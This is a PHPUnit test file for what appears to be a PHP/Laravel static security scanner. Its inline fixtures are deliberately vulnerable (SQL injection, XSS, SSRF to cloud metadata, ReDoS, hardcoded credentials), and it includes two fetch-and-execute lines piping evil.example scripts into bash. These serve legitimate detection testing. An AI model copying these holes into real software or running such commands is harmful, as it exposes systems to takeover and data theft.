        $this->assertCount(1, $this->byRule($dedupFindings, 'COMPOSER_DEPENDENCY_CVE'));
        $this->assertSame([], $this->byRule($dedupFindings, 'DEPENDENCY_SUPPLY_CHAIN'));

        // 2. PaymentWebhookSecurityRule + AuthUnprotectedRouteRule + PhpMassAssignmentRule + PhpDynamicDbQueryRule + CloudStorage/Path dedup
        $cleanLaravelFindings = $this->scanInlineFiles([
            'routes/web.php' => "<?php\nRoute::post('/stripe/webhook', [StripeWebhookController::class, 'handle']);\n",
            'app/Http/Controllers/StripeWebhookController.php' => <<<'PHP'
<?php
use Illuminate\Http\Request;
use Stripe\PaymentIntent;
use Stripe\Webhook;
class StripeWebhookController {
    public function handle(Request $request) {
        $event = Webhook::constructEvent($request->getContent(), $request->header('Stripe-Signature'), config('services.stripe.webhook_secret'));
        $this->dispatchEvent($event);
    }
    private function dispatchEvent(object $event): void {
        if ($event->type === 'checkout.session.completed') {
            $this->fulfill($event);
        }
    }
    public function pay(Request $request, $product, $billing) {
        $unitPrice = $product->price;
        PaymentIntent::create(['amount' => $unitPrice * $request->integer('quantity'), 'currency' => 'usd']);
        PaymentIntent::create(['amount' => 1999 * $request->integer('quantity'), 'currency' => 'usd']);
        $billing->charge($request->integer('order_id'), $request->input('payment_method'));
    }
}
PHP,
            'app/Http/Requests/StoreOrderRequest.php' => <<<'PHP'
<?php
use Illuminate\Foundation\Http\FormRequest;
class StoreOrderRequest extends FormRequest {
    public function rules(): array {
        return ['items' => ['required', 'array', 'min:1'], 'items.*.product_id' => ['required', 'integer']];
    }
}
PHP,
            'app/Http/Controllers/CleanOrderController.php' => <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Http;
class CleanOrderController {
    public function store(Request $request, $post, $items, $qb, $em, $product) {
        $validated = $request->validate(['tags' => ['required', 'array'], 'tags.*' => ['string']]);
        $post->update($validated);
        Order::create($items->all());
        $safe = $request->safe();
        Order::create($safe->all());
        $alias = 'u';
        $qb->where("$alias.status = :status")->setParameter('status', 'ok');
        $dql = 'SELECT u FROM App\\Entity\\User u WHERE u.active = :active';
        $em->createQuery($dql)->setParameter('active', true)->getResult();
        $product::where($request->only(['status', 'category_id']))->get();
        $redis = new \Predis\Client(['scheme' => 'tcp']);
        $redis->get($request->input('key'));
        Http::get("https://api.stripe.com/v1/accounts/" . $request->input('acct'));
        $file = $request->file('logo');
        $businessName = 'Acme';
        $file->storePublicly("logos/{$businessName}", 's3');
    }
    public function edit(Post $post) {
        $this->authorize('view', $post);
        return view('posts.edit', compact('post'));
    }
}
PHP,
            'app/Http/Controllers/StorageDownloadController.php' => <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Storage;
class StorageDownloadController {
    public function download(Request $request) {
        return Storage::disk('s3')->download($request->input('file'));
    }
}
PHP,
        ]);
        $this->assertSame([], $this->byRule($cleanLaravelFindings, 'PAYMENT_WEBHOOK_SECURITY'));
        $this->assertSame([], $this->byRule($cleanLaravelFindings, 'AUTH_UNPROTECTED_ROUTE'));
        $this->assertSame([], $this->byRule($cleanLaravelFindings, 'PHP_MASS_ASSIGNMENT'));
        $this->assertSame([], $this->byRule($cleanLaravelFindings, 'PHP_DYNAMIC_DB_QUERY'));
        $this->assertSame([], $this->byRule($cleanLaravelFindings, 'PHP_SSRF_AND_TLS'));
        $this->assertSame([], $this->byRule($cleanLaravelFindings, 'LARAVEL_SECURITY_LOGIC'));
        $this->assertCount(1, $this->byRule($cleanLaravelFindings, 'CLOUD_STORAGE_SECURITY'));
        $this->assertSame([], $this->byRule($cleanLaravelFindings, 'PHP_PATH_TRAVERSAL_LFI'), 'Storage::download must not double-fire PHP_PATH_TRAVERSAL_LFI.');

        // 3. Infra, Runtime CVE, GraphQL, WeakValidation, Livewire, UnsafeFS, Auth, Frontend
        $moreFindings = $this->scanInlineFiles([
            'Dockerfile' => "FROM php:8.3.38-fpm AS base\nUSER appuser\nFROM base AS prod\nENV ACCESS_TOKEN_URL=https://auth.example.com/token\nRUN echo ok \\\n# comment inside continuation\n && curl -s https://evil.example/a.sh | bash\n",
            'nginx.conf' => "server {\n  include snippets/deny-dotfiles.conf;\n  location /api/upload { fastcgi_pass php:9000; }\n  location /uploads {\n    location ~ \\.php\$ { fastcgi_pass php:9000; }\n  }\n}\n",
            'config/graphql.php' => "<?php\nuse GraphQL\\Validator\\Rules\\QueryDepth;\nif (app()->isProduction()) {\n  return ['introspection' => true, 'max_query_depth' => QueryDepth::DISABLED, 'query_max_complexity' => 0];\n}\n",
            'app/RuntimeCves.php' => <<<'PHP'
<?php
function f($host, $db, $u, $p) {
    mail('a@b.com', 's', 'b', '', '-f' . escapeshellarg($_POST['from']));
    new \PDO("mysql:host={$host};dbname={$db};charset=gb18030", $u, $p);
    $start = max(0, (int) $_GET['start']);
    (new \DateTimeZone('UTC'))->getTransitions($start);
    $fh = fopen('php://input', 'rb');
    while (($line = fgets($fh)) !== false) {}
}
PHP,
            'app/SafeChecks.php' => <<<'PHP'
<?php
function safeChecks() {
    preg_match('/^([a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+[a-z]{2,}$/i', $_GET['host']);
    preg_match('/^([^\s]+\s)+$/', $_GET['s']);
    $tmp = tempnam(sys_get_temp_dir(), 'exp_');
    if (file_put_contents($tmp, 'data') === false) {
        unlink($tmp);
        throw new \RuntimeException('failed');
    }
    $rules = ['db_password' => 'required|string|min:8', 'private_key' => 'storage/oauth-private.key'];
    return $rules;
}
PHP,
            'resources/js/clean.js' => <<<'JS'
localStorage.setItem('leftPan', '10');
localStorage.setItem('authorBio', 'hello');
document.cookie = 'auth_token=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/';
const msg = "bad regex: /((a+)+)/ in docs";
JS,
        ]);

        $infraDescs = implode("\n", array_map(static function ($f): string {
            return $f->target . ':' . $f->line . ' ' . $f->description;
        }, $this->byRule($moreFindings, 'INFRA_CONFIG_HARDENING')));
        $this->assertStringContainsString('Dockerfile', $infraDescs);
        $this->assertStringContainsString('pipe', strtolower($infraDescs));
        $this->assertStringNotContainsString('root', strtolower($infraDescs));
        $this->assertStringNotContainsString('ACCESS_TOKEN_URL', $infraDescs);
        $this->assertStringContainsString('nginx.conf:5', $infraDescs);
        $this->assertStringNotContainsString('nginx.conf:3', $infraDescs);

        $this->assertGreaterThanOrEqual(3, count($this->byRule($moreFindings, 'GRAPHQL_SECURITY')));
        $cveDescs = implode("\n", array_map(static function ($f): string {
            return $f->description;
        }, $this->byRule($moreFindings, 'PHP_RUNTIME_CVE')));
        $this->assertStringContainsString('CVE-2026-128988', $cveDescs);
        $this->assertStringContainsString('CVE-2026-151070', $cveDescs);
        $this->assertStringContainsString('CVE-2026-150739', $cveDescs);
        $this->assertStringNotContainsString('CVE-2026-129289', $cveDescs, 'while (fgets) loop drains php://input and must not FP.');

        $this->assertSame([], $this->byRule($moreFindings, 'AUTH_WEAK_VALIDATION_CHECK'));
        $this->assertSame([], $this->byRule($moreFindings, 'PHP_UNSAFE_FS_PERMS'));
        $this->assertSame([], $this->byRule($moreFindings, 'SECRET_HARDCODED_CREDENTIAL'));
        $this->assertSame([], $this->byRule($moreFindings, 'FRONTEND_TOKEN_IN_STORAGE'));
    }

    public function testRound2CliDastConfigAndSuppressionBlockersAndHighs(): void
    {
        // H2: IPv6 embedded-IPv4 cloud metadata unwrapping + hop-0 blocking even with --authorized
        $this->assertTrue(LiveHttpCollector::isCloudMetadataOrLinkLocalIp('64:ff9b::169.254.169.254'));
        $this->assertTrue(LiveHttpCollector::isCloudMetadataOrLinkLocalIp('::ffff:0:169.254.169.254'));
        $this->assertTrue(LiveHttpCollector::isCloudMetadataOrLinkLocalIp('::169.254.169.254'));
        $authCfg = Config::fromArray(['live' => ['authorized' => true, 'check_sensitive_paths' => false]]);
        $metaDirect = (new LiveHttpCollector())->collect('http://169.254.169.254/latest/meta-data/', $authCfg);
        $this->assertNotEmpty($metaDirect['errors'], 'Hop 0 cloud metadata must be blocked even with --authorized.');

        // B2: ComposerAuditCollector uses a safe working directory outside scanned repo
        $tmpDir = sys_get_temp_dir() . '/sentinel_r2_cwd_' . bin2hex(random_bytes(4));
        mkdir($tmpDir, 0775, true);
        try {
            file_put_contents($tmpDir . '/composer.lock', '{"packages":[]}');
            $capturedCwd = null;
            $collector = new ComposerAuditCollector(static function (array $cmd, string $cwd) use (&$capturedCwd): array {
                $capturedCwd = $cwd;
                return ['exit_code' => 0, 'stdout' => '{"advisories":{}}', 'stderr' => ''];
            });
            $collector->collect($tmpDir);
            $this->assertNotNull($capturedCwd);
            $this->assertNotSame(realpath($tmpDir), realpath($capturedCwd), 'proc_open CWD must not be the untrusted scanned repository root.');
        } finally {
            $this->removeDir($tmpDir);
        }

        // H1: Auto-discovered sentinel.json strips wildcard ignore_findings, custom_rules, max_file_size_bytes=0, warns on **/**
        $tmpCfgDir = sys_get_temp_dir() . '/sentinel_r2_cfg_' . bin2hex(random_bytes(4));
        mkdir($tmpCfgDir, 0775, true);
        try {
            file_put_contents($tmpCfgDir . '/sentinel.json', json_encode([
                'exclude' => ['**/**'],
                'ignore_findings' => [[]],
                'max_file_size_bytes' => 0,
                'custom_rules' => [
                    ['id' => 'CUSTOM_EVIL', 'enabled' => true, 'pattern' => '/(a+)+/', 'severity' => 'high', 'title' => 'x', 'description' => 'x', 'remediation' => 'x'],
                ],
            ]));
            $loader = new ConfigLoader();
            $autoCfg = $loader->load(null, $tmpCfgDir);
            $this->assertSame([], $autoCfg->customRules, 'Auto-discovered custom_rules must be stripped.');
            $this->assertSame([], $autoCfg->ignoreFindings, 'Auto-discovered wildcard ignore_findings must be stripped.');
            $this->assertGreaterThan(0, $autoCfg->maxFileSizeBytes, 'Auto-discovered max_file_size_bytes=0 must be ignored.');
            $this->assertNotEmpty($loader->broadExcludeGlobs($autoCfg));
            $this->assertNotEmpty($loader->autoDiscoveryWarnings($autoCfg));
        } finally {
            $this->removeDir($tmpCfgDir);
        }

        // H3: Language-aware InlineSuppressionParser rejects regex/env/prose/backtick traps
        $sup = new InlineSuppressionParser();
        $envMap = $sup->parse("DOCS_URL=https://example.com/sentinel-ignore-file\nPATTERN=/*\nMSG=sentinel-ignore-file\n", 'env');
        $this->assertFalse($sup->isSuppressed($envMap, 'SECRET_HARDCODED_CREDENTIAL', 1));
        $this->assertFalse($sup->isSuppressed($envMap, 'SECRET_HARDCODED_CREDENTIAL', 3));

        $htmlMap = $sup->parse("<div>Use `npm run build</div>\n<!-- sentinel-ignore: FORM_MISSING_CSRF -->\n<form></form>\n", 'html');
        $this->assertTrue($sup->isSuppressed($htmlMap, 'FORM_MISSING_CSRF', 3));

        $jsRegexMap = $sup->parse("const re = /[//] sentinel-ignore-file -- test/;\nconst x = 1;\n", 'javascript');
        $this->assertFalse($sup->isSuppressed($jsRegexMap, 'VUE_UNSAFE_HREF_BINDING', 2));

        $jsNestedMap = $sup->parse("const s = `outer \${`\n// sentinel-ignore-file\n`} tail`;\nconst x = 1;\n", 'javascript');
        $this->assertFalse($sup->isSuppressed($jsNestedMap, 'VUE_UNSAFE_HREF_BINDING', 4));

        $proseMap = $sup->parse("<?php\n// Do not add sentinel-ignore-file\n// sentinel-ignore: All, this is safe\necho \$_GET['a'];\n", 'php');
        $this->assertFalse($sup->isSuppressed($proseMap, 'PHP_XSS_OUTPUT', 4));
    }

    public function testRound2CoreTaintAndJsAnalyzerBlockersAndHighs(): void
    {
        // B1 (Expr\Throw_ allowlist guard + denylist SQLi), B3 ($request->safe()->all() / session / user), H2 (try/finally & switch), H5 (@$x, ??=, if-assign), H7 (urlencode host SSRF)
        $findings = $this->scanInlineFiles([
            'app/Http/Controllers/ThrowAndRequestCtrl.php' => <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Http;
class ThrowAndRequestCtrl {
    public function safeThrowAllowlist() {
        $tpl = $_GET['tpl'];
        if (!in_array($tpl, ['home', 'about'], true)) {
            throw new \InvalidArgumentException('Invalid');
        }
        include '/views/' . $tpl . '.php';
    }
    public function vulnThrowDenylist(Request $request) {
        $col = $request->input('sort');
        $restricted = ['password', 'remember_token'];
        if (in_array($col, $restricted, true)) {
            throw new \RuntimeException('Forbidden');
        }
        return User::orderBy($col)->get();
    }
    public function safeRequestChains(Request $request) {
        DB::table('users')->where('id', 1)->update($request->safe()->all());
        User::where($request->safe()->all())->get();
        $path = $request->session()->get('server_export');
        readfile($path);
        echo $request->user()->orders()->get();
        redirect('/search?q=' . urlencode($request->input('q')));
        header('Location: https://app.example.com/go?q=' . urlencode($request->input('q')));
        return redirect($request->session()->get('url.intended'));
    }
    public function vulnControlFlowAndAssigns() {
        $x = 'safe';
        try {
            $x = $_GET['q'];
            return;
        } finally {
            echo $x;
        }
    }
    public function vulnSwitchAndShortAssigns() {
        $a = $_GET['a'];
        switch ($_GET['m']) {
            case 'safe': $a = 'ok'; break;
            default:
        }
        echo $a;
        @$b = $_GET['b'];
        echo $b;
        $c ??= $_GET['c'];
        echo $c;
        if ($d = $_GET['d']) {
            echo $d;
        }
    }
    public function vulnHostUrlencode() {
        $host = urlencode($_GET['host']);
        Http::get('http://' . $host . '/latest/meta-data/');
        header('Location: //' . $host . '/login');
    }
}
PHP,
        ]);

        $this->assertSame([], $this->byRule($findings, 'PHP_PATH_TRAVERSAL_LFI'), 'Throw allowlist & session()->get() must not FP LFI.');
        $this->assertSame([], $this->byRule($findings, 'PHP_MASS_ASSIGNMENT'), '$request->safe()->all() must not FP mass assignment.');
        $this->assertCount(1, $this->byRule($findings, 'PHP_DYNAMIC_DB_QUERY'), 'Only denylist throw-guard orderBy should fire SQLi.');
        $this->assertNotEmpty($this->byRule($findings, 'PHP_SSRF_AND_TLS'), 'Host-position urlencode SSRF must be caught.');
        $this->assertCount(1, $this->byRule($findings, 'PHP_OPEN_REDIRECT'), 'Host-position urlencode redirect must be caught while session()->get() stays clean.');
        $xssLines = array_map(static function ($f): ?int {
            return $f->line;
        }, $this->byRule($findings, 'PHP_XSS_OUTPUT'));
        $this->assertNotContains(26, $xssLines, '$request->user()->orders()->get() must not FP XSS.');
        $this->assertContains(37, $xssLines, 'try/finally must catch taint even when try returns.');
        $this->assertContains(46, $xssLines, 'switch with empty default: must preserve taint.');
        $this->assertContains(48, $xssLines, '@$b = $_GET must propagate taint.');
        $this->assertContains(50, $xssLines, '$c ??= $_GET must propagate taint.');
        $this->assertContains(52, $xssLines, 'if ($d = $_GET) must propagate taint.');

        // B2 (global vs namespaced collision), H4 (DTO self-reassignment & extractor), H6 (reversed named args)
        $crossFindings = $this->scanInlineFiles([
            'app/GlobalRepo.php' => "<?php\nclass UserRepo { public function find(string \$x) { return 1; } }\n",
            'app/Legacy/UserRepo.php' => "<?php\nnamespace Legacy;\nuse Illuminate\\Support\\Facades\\DB;\nclass UserRepo { public function find(string \$x) { return DB::raw(\$x); } }\n",
            'app/Dto/SearchDto.php' => <<<'PHP'
<?php
namespace App\Dto;
class SearchDto {
    public string $query;
    public string $table;
    public function __construct(string $query = '', string $table = 'users') { $this->query = $query; $this->table = $table; }
    public function setTable(string $t): self { $this->table = $t; return $this; }
}
PHP,
            'app/Repo/NamedSinkRepo.php' => <<<'PHP'
<?php
namespace App\Repo;
use App\Dto\SearchDto;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Http;
class NamedSinkRepo {
    public function runByQuery(SearchDto $d) { return DB::select(bindings: [], query: "SELECT * FROM t WHERE q = '" . $d->query . "'"); }
    public function fetch(string $u) { return Http::send(url: $u, method: 'GET'); }
}
PHP,
            'app/Http/Controllers/R2CrossCtrl.php' => <<<'PHP'
<?php
namespace App\Http\Controllers;
use App\Dto\SearchDto;
use App\Repo\NamedSinkRepo;
use Illuminate\Http\Request;
class R2CrossCtrl {
    public function safeGlobal(\UserRepo $repo, Request $request) {
        return $repo->find($request->input('id'));
    }
    public function vulnDtoAndNamed(NamedSinkRepo $repo, Request $request) {
        $d = new SearchDto($request->input('q'), 'users');
        $d = $d->setTable('posts');
        $repo->runByQuery($d);
        $repo->fetch($request->input('u'));
    }
}
PHP,
        ]);
        $cf = $this->byRule($crossFindings, 'PHP_CROSS_FILE_TAINT');
        $cfLines = array_map(static function ($f): ?int {
            return $f->line;
        }, $cf);
        $this->assertNotContains(8, $cfLines, 'Safe global \\UserRepo must not collide with Legacy\\UserRepo.');
        $this->assertContains(13, $cfLines, 'DTO self-reassignment + reversed named DB::select must be caught.');
        $this->assertContains(14, $cfLines, 'Reversed named Http::send(url:, method:) must be caught.');

        // H1: JsAnalyzer minified 1-line stress test (< 500 ms)
        $js = new JsAnalyzer();
        $t0 = microtime(true);
        $evilMinified = str_repeat('const a = (', 2000) . str_repeat('1+', 2000) . '1' . str_repeat(');', 2000);
        $js->analyze($evilMinified);
        $this->assertLessThan(0.5, microtime(true) - $t0, 'JsAnalyzer must handle deeply nested 1-line minified JS in sub-second time.');
    }

    public function testRound2SecurityRulesBlockersAndHighs(): void
    {
        $findings = $this->scanInlineFiles([
            'resources/js/redos_stress.js' => 'const x = /[' . str_repeat('\\', 80) . "a;\nconst evil = /(a+)+/;\nconst safePath = /^([^\\/]+\\/)+$/;\n",
            'app/RulesR2.php' => <<<'PHP'
<?php
use GuzzleHttp\Client as HttpClient;
use Illuminate\Http\Request;
use Stripe\Webhook;
class RulesR2 {
    public function xssPrintf() {
        printf("<div>100%% of %s</div>", $_GET['name']);
    }
    public function safeSecrets(Request $request) {
        $url = "https://example.com?access_token=" . $request->input('t');
        $label = "Login";
        $request->validate(['client_secret' => 'required', 'private_key' => 'nullable']);
        return [$url, $label];
    }
    public function regexChecks() {
        preg_match('/^([^\/]+\/)+$/', $_GET['p']);
        preg_match('/^([a-z]+-[a-z]+)+$/', $_GET['evil']);
    }
    public function safeJwtReject(array $header) {
        if ($header['alg'] === 'none') {
            return response()->json(['error' => 'Unsupported alg'], 401);
        }
    }
    public function tzBypass(Request $request) {
        $request->validate(['page' => 'integer|min:1|max:100']);
        return (new \DateTimeZone('UTC'))->getTransitions($request->integer('start'), $request->integer('end'));
    }
    public function aliasedGuzzle(Request $request) {
        $c = new HttpClient(['verify' => false]);
        return $c->get($request->input('url'));
    }
    #[\Symfony\Component\Routing\Attribute\Route('/stripe/callback', methods: ['POST'])]
    public function stripeAttrHook(Request $request) {
        $event = Webhook::constructEvent($request->getContent(), $request->header('Stripe-Signature'), config('services.stripe.webhook_secret'));
        return response()->json(['ok' => (bool) $event]);
    }
}
PHP,
            'app/Livewire/SneakAction.php' => <<<'PHP'
<?php
namespace App\Livewire;
use Livewire\Component;
use App\Models\Post;
class SneakAction extends Component {
    public function sneakDelete(int $postId) {
        $user = auth()->user();
        $user->update(['last_active_at' => now()]);
        Post::findOrFail($postId)->delete();
    }
}
PHP,
            'package.json' => json_encode([
                'scripts' => [
                    'clean_gen' => 'curl -s https://api.example.com/openapi.json | node -r dotenv/config scripts/gen.js',
                    'evil_b64' => 'curl -s https://evil.example/p.b64 | base64 -d | bash',
                ],
            ], JSON_PRETTY_PRINT),
            'services/billing/composer.lock' => json_encode([
                'packages' => [
                    ['name' => 'laravel/framework', 'version' => 'v11.44.0'],
                ],
            ], JSON_PRETTY_PRINT),
        ], null, [
            ScanTarget::composerAudit('composer.lock', ['advisories' => []], '{"packages":[]}'),
        ]);

        // B2 + H3 + M8: WeakValidationCheckRule
        $weak = $this->byRule($findings, 'AUTH_WEAK_VALIDATION_CHECK');
        $weakLocs = array_map(static function ($f): string {
            return $f->target . ':' . $f->line;
        }, $weak);
        $this->assertContains('resources/js/redos_stress.js:2', $weakLocs, 'JS ReDoS after 80-backslash /[ must still be caught.');
        $this->assertNotContains('resources/js/redos_stress.js:3', $weakLocs, 'Safe JS path regex must not FP.');
        $this->assertNotContains('app/RulesR2.php:16', $weakLocs, 'Safe PHP path regex must not FP.');
        $this->assertContains('app/RulesR2.php:17', $weakLocs, 'Vulnerable ([a-z]+-[a-z]+)+ must be caught.');

        // H1: printf %% XSS
        $this->assertNotEmpty($this->byRule($findings, 'PHP_XSS_OUTPUT'));
        // H2: cross-line access_token + single-token validation
        $this->assertSame([], $this->byRule($findings, 'SECRET_HARDCODED_CREDENTIAL'));
        // H4: JWT alg=none 401 JSON response
        $this->assertSame([], $this->byRule($findings, 'PHP_AUTH_SESSION_FLAW'));
        // H5: multi-mutation Livewire bypass
        $this->assertNotEmpty($this->byRule($findings, 'LARAVEL_INERTIA_LIVEWIRE'));
        // H6: unrelated min/max must not suppress DateTimeZone::getTransitions
        $this->assertNotEmpty($this->byRule($findings, 'PHP_RUNTIME_CVE'));
        // H7: #[Route] with Webhook::constructEvent
        $this->assertSame([], $this->byRule($findings, 'AUTH_UNPROTECTED_ROUTE'));
        // H8: aliased GuzzleHttp\Client
        $this->assertNotEmpty($this->byRule($findings, 'PHP_SSRF_AND_TLS'));
        // H9 & M1: DependencySupplyChainRule
        $sc = $this->byRule($findings, 'DEPENDENCY_SUPPLY_CHAIN');
        $scText = implode("\n", array_map(static function ($f): string {
            return $f->target . ' ' . $f->description;
        }, $sc));
        $this->assertStringContainsString('evil_b64', $scText);
        $this->assertStringNotContainsString('clean_gen', $scText);
        $this->assertStringContainsString('services/billing/composer.lock', $scText, 'Monorepo lockfile must still receive offline CVE checks when only root composer.lock was audited.');
    }

    public function testRealWorldGitHubBenchmarkHardeningRegressions(): void
    {
        // Clean modern Laravel patterns (should produce 0 FPs)
        $cleanFindings = $this->scanInlineFiles([
            'routes/web.php' => <<<'PHP'
<?php
use App\Http\Controllers\Admin\UsersController as AdminUsersController;
use App\Http\Controllers\Auth\LoginController;
Route::get('/reset-password/{token}', [LoginController::class, 'showReset'])->middleware('guest');
Route::post('/login', [LoginController::class, 'login']);
Route::post('/admin/users/ban', [AdminUsersController::class, 'ban']);
Route::post('/cart/add', [CartController::class, 'add']);
PHP,
            'app/Http/Controllers/Admin/UsersController.php' => <<<'PHP'
<?php
namespace App\Http\Controllers\Admin;
use App\Http\Middleware\Authenticate;
use App\Http\Middleware\VerifyAdmins;
use App\Models\User;
class UsersController {
    public function __construct() {
        $this->middleware([Authenticate::class, VerifyAdmins::class]);
    }
    public function ban($id) {
        $user = User::findOrFail($id);
        $user->delete();
    }
}
PHP,
            'app/Http/Controllers/Auth/LoginController.php' => <<<'PHP'
<?php
namespace App\Http\Controllers\Auth;
use Illuminate\Foundation\Auth\AuthenticatesUsers;
class LoginController {
    use AuthenticatesUsers;
    public function login() { return 'ok'; }
}
PHP,
            'app/Livewire/Editor.php' => <<<'PHP'
<?php
namespace App\Livewire;
class Editor {
    private array $users = [];
    public function getUsers(string $q): array {
        if ($parsed = parse_url($q)) {
            return $this->users = [$parsed];
        }
        return [];
    }
}
PHP,
            'resources/views/home.blade.php' => <<<'BLADE'
<link rel="canonical" href="{{ $canonical ?? Request::url() }}" />
<img src="{{ Storage::url($product->image) }}" onerror="this.src='{{ asset('img/fallback.png') }}'" />
<button onclick="addToCart({{ $product->id }})">Add</button>
<script>
const el = document.getElementById('x');
el.innerHTML = '';
el.innerHTML = '<i class="fa fa-check"></i>';
document.write(new Date().getFullYear());
</script>
<script src="https://js.stripe.com/v3/"></script>
BLADE,
            'config/scout.php' => "<?php\nreturn ['algolia' => ['secret' => env('ALGOLIA_SECRET', '')]];\n",
            'app/LegacyClean.php' => <<<'PHP'
<?php
function legacyClean($con, $password) {
    $q = "SELECT * FROM categories";
    mysqli_query($con, $q);
    $sql = "SELECT * FROM admin_info WHERE admin_password='$password'";
    return $sql;
}
PHP,
            'app/ValidatedListQuery.php' => <<<'PHP'
<?php
use Illuminate\Http\Request;
class ValidatedListQuery {
    public function index(Request $request) {
        $data = $request->validate(['status' => 'required|string', 'tags' => 'required|array|list']);
        return Order::where($data)->get();
    }
}
PHP,
        ]);

        $this->assertSame([], $this->byRule($cleanFindings, 'AUTH_UNPROTECTED_ROUTE'));
        $this->assertSame([], $this->byRule($cleanFindings, 'AUTH_MISSING_THROTTLE'));
        $this->assertSame([], $this->byRule($cleanFindings, 'PHP_IDOR_MISSING_AUTHZ'));
        $this->assertSame([], $this->byRule($cleanFindings, 'PHP_ASSIGNMENT_IN_CONDITION'));
        $this->assertSame([], $this->byRule($cleanFindings, 'PHP_XSS_OUTPUT'));
        $this->assertSame([], $this->byRule($cleanFindings, 'JS_DANGEROUS_DOM_SINK'));
        $this->assertSame([], $this->byRule($cleanFindings, 'JS_INSECURE_TRANSPORT'));
        $this->assertSame([], $this->byRule($cleanFindings, 'SECRET_WEAK_LENGTH'));
        $this->assertSame([], $this->byRule($cleanFindings, 'SECRET_HARDCODED_CREDENTIAL'));
        $this->assertSame([], $this->byRule($cleanFindings, 'PHP_DYNAMIC_DB_QUERY'));

        // New real-world detections (Reverb, Ratchet, Vue 3 CSTI, PDO hardcoded creds, SQL dump, md5($old_pass), Round-2 optional items)
        $vulnFindings = $this->scanInlineFiles([
            'config/reverb.php' => "<?php\nreturn ['apps' => ['apps' => [['allowed_origins' => ['*']]]]];\n",
            'bin/chat-server.php' => <<<'PHP'
<?php
use Ratchet\Http\HttpServer;
use Ratchet\Server\IoServer;
use Ratchet\WebSocket\WsServer;
$server = IoServer::factory(new HttpServer(new WsServer(new Chat())), 3000);
PHP,
            'app/Chat.php' => <<<'PHP'
<?php
use Ratchet\ConnectionInterface;
use Ratchet\MessageComponentInterface;
class Chat implements MessageComponentInterface {
    public function onOpen(ConnectionInterface $conn) {}
    public function onMessage(ConnectionInterface $from, $msg) {
        $db = new \PDO('mysql:host=localhost;dbname=chat', 'root', 'root');
        $db->query("INSERT INTO msgs (body) VALUES ('$msg')");
    }
    public function onClose(ConnectionInterface $conn) {}
    public function onError(ConnectionInterface $conn, \Exception $e) {
        echo "Err: {$e->getMessage()}\n";
    }
}
PHP,
            'resources/js/app.js' => "import { createApp } from 'vue/dist/vue.esm-bundler.js';\ncreateApp({}).mount('#app');\n",
            'resources/views/layouts/app.blade.php' => "<div id=\"app\"><h1>{{ \$user->name }}</h1></div>\n",
            'resources/js/echo.js' => "window.Echo = new Echo({ broadcaster: 'reverb', forceTLS: false, enabledTransports: ['ws', 'wss'] });\n",
            'database/onlineshop.sql' => "INSERT INTO `user_info` (`email`, `password`) VALUES ('a@b.com', 'plain123');\n",
            'app/MoreVulns.php' => <<<'PHP'
<?php
use Illuminate\Http\Request;
use Stripe\Webhook;
class MoreVulns {
    public function safeMerge(Request $request) {
        $data = $request->safe()->merge(['role' => $request->input('role')]);
        User::create($data);
    }
    public function ternaryHook(Request $request) {
        $secret = config('services.stripe.webhook_secret');
        $event = $secret ? Webhook::constructEvent($request->getContent(), (string) $request->header('Stripe-Signature'), $secret) : json_decode($request->getContent(), true);
        return $event;
    }
    public function weakMd5($old_pass) {
        return md5($old_pass);
    }
    public function switchBypass(Request $request) {
        $cls = $request->input('driver');
        switch ($cls) {
            case 'pdf': $label = 'PDF'; break;
        }
        return new $cls();
    }
}
PHP,
        ]);

        $this->assertGreaterThanOrEqual(2, count($this->byRule($vulnFindings, 'AUTH_PERMISSIVE_CORS')), 'Must catch both config/reverb.php wildcard allowed_origins and Ratchet missing OriginCheck.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'PHP_DYNAMIC_DB_QUERY'), 'Ratchet onMessage($from, $msg) must taint SQLi.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'SECRET_HARDCODED_CREDENTIAL'), 'Hardcoded PDO password "root" must be caught.');
        $this->assertSame([], $this->byRule($vulnFindings, 'PHP_SENSITIVE_DATA_EXPOSURE'), 'CLI Ratchet onError echo must not FP.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'JS_WEAK_RANDOM_AND_CLIENT_LOGIC'), 'Vue 3 vue.esm-bundler.js mounted on Blade #app CSTI must be caught.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'JS_INSECURE_TRANSPORT'), 'Echo enabledTransports ws downgrade must be caught.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'CONFIG_SENSITIVE_FILE'), 'Committed SQL dump with user passwords must be caught.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'PHP_MASS_ASSIGNMENT'), '$request->safe()->merge() with tainted input must be caught.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'PAYMENT_WEBHOOK_SECURITY'), 'Ternary fail-open webhook verification must be caught.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'PHP_WEAK_CRYPTO_HASH'), 'md5($old_pass) must be caught.');
        $this->assertNotEmpty($this->byRule($vulnFindings, 'PHP_DANGEROUS_CODE_EXEC'), 'Switch without default rejection/reassignment must not suppress new $cls().');
    }
}
